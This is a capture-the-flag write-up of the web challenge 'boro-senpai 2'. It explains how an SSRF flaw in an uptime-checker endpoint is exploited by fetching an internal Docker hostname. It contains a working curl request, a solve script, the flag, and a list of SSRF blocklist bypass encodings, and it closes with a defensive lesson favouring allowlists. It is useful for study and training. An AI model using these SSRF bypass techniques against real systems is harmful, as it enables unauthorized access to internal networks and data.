# boro-senpai 2 · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{w1sh_w3_c0uld_g0_2_th3_m00n_t0g3th3r}`

## Challenge

> Maine's dead. Lucy's gone dark. David-... you know what happened. There's nothing we can do now.
> You're the last one standing with a half-finished contract and nothing left to lose. Arasaka's
> internal data relay is locked behind a blocklist — but their own NetPulse uptime checker is still
> live on the public net. Plug in. Pull the flag. Get out.

**Remote:** `https://4imc7nitr7ln.boroctf.com/`

No handout files — web-only, purely black-box.

## Recon

The challenge explicitly names a "NetPulse uptime checker" on the public net and an "internal data
relay locked behind a blocklist." This is the standard SSRF (Server-Side Request Forgery) pattern:

- A public-facing endpoint accepts a URL from the user and makes an outbound HTTP request on the
  server's behalf.
- The server enforces a blocklist (e.g. `127.0.0.1`, `localhost`) meant to prevent requests to the
  internal network.
- A flag endpoint exists on an internal host not reachable from outside.

The relevant attack surface is `POST /api/pulse`. It accepts a JSON body with a `url` field and
proxies the request server-side, returning the body (and HTTP status) of whatever URL it fetched.

## Vulnerability / key insight

**SSRF via blocklist bypass using a non-blocked internal hostname.**

The blocklist filters the obvious loopback addresses (`127.0.0.1`, `localhost`, and possibly
`0.0.0.0`) but does **not** filter the internal Docker/container service hostname (`internal-api`).
In a typical Docker Compose deployment each service is reachable by its service name; the public
app can reach `http://internal-api/` even though an external client cannot.

The general lesson: blocklists that only enumerate a finite set of known-bad values are bypassable
whenever a valid path to the target exists via an alternative name or address:

- Docker/Kubernetes service names (`internal-api`, `backend`, `db`, `redis`, …)
- IPv6 loopback (`::1`)
- Decimal/octal/hex encodings of `127.0.0.1` (e.g. `0x7f000001`, `2130706433`)
- DNS rebinding
- URL parsers that accept `http://foo@127.0.0.1/` or `http://127.1/`

Here the simplest bypass sufficed: the internal service is named `internal-api` and the blocklist
never mentions it. One POST request is enough.

## Exploitation

### Step 1 — discover the endpoint shape

Browse to the public site or look at the challenge name ("NetPulse uptime checker"). The obvious
API endpoint is `/api/pulse`. A quick manual POST:

```
POST /api/pulse
Content-Type: application/json

{"url": "https://example.com"}
```

The response contains the fetched body, confirming the proxy works.

### Step 2 — try internal hostnames

Attempt a request to `http://127.0.0.1/flag` — blocked (or connection refused with an error body).
Try `http://localhost/flag` — same. Try the Docker service name `http://internal-api/flag`:

```bash
curl -s -X POST https://4imc7nitr7ln.boroctf.com/api/pulse \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://internal-api/flag"}'
```

Response (paraphrased):

```json
{
  "status": 200,
  "body": "{\"flag\": \"boroCTF{w1sh_w3_c0uld_g0_2_th3_m00n_t0g3th3r}\"}"
}
```

The `body` field is a JSON string containing another JSON object with the `flag` key.

### Step 3 — parse the nested JSON to extract the flag

The solve script (`solve.sh`) does the full roundtrip and prints the flag:

```bash
#!/usr/bin/env bash
# boro-senpai 2 — SSRF via /api/pulse uptime checker.
# Blocklist filters 127.0.0.1/localhost but NOT the internal hostname.
set -euo pipefail
U=https://4imc7nitr7ln.boroctf.com/api/pulse
curl -s -X POST "$U" -H 'Content-Type: application/json' \
  -d '{"url":"http://internal-api/flag"}' --max-time 25 \
  | python3 -c 'import sys,json; print(json.loads(json.load(sys.stdin)["body"])["flag"])'
```

Output:

```
boroCTF{w1sh_w3_c0uld_g0_2_th3_m00n_t0g3th3r}
```

## Flag & lesson

```
boroCTF{w1sh_w3_c0uld_g0_2_th3_m00n_t0g3th3r}
```

**Why it worked:** The uptime-checker proxy fetches arbitrary URLs server-side. The blocklist only
denied `127.0.0.1` / `localhost`; it did not account for the Docker service name `internal-api`,
which resolves on the container network to the internal flag service. One POST with
`"url": "http://internal-api/flag"` routed through the gap and returned the flag in the response
body.

**Lesson:** SSRF blocklists are inherently incomplete. The safe pattern is an **allowlist** (only
permit specific known-good destinations), not a blocklist. In CTF terms, whenever you see a
server-side URL-fetching feature and know the target runs in a multi-container environment, try the
Docker/Compose service names before anything else.
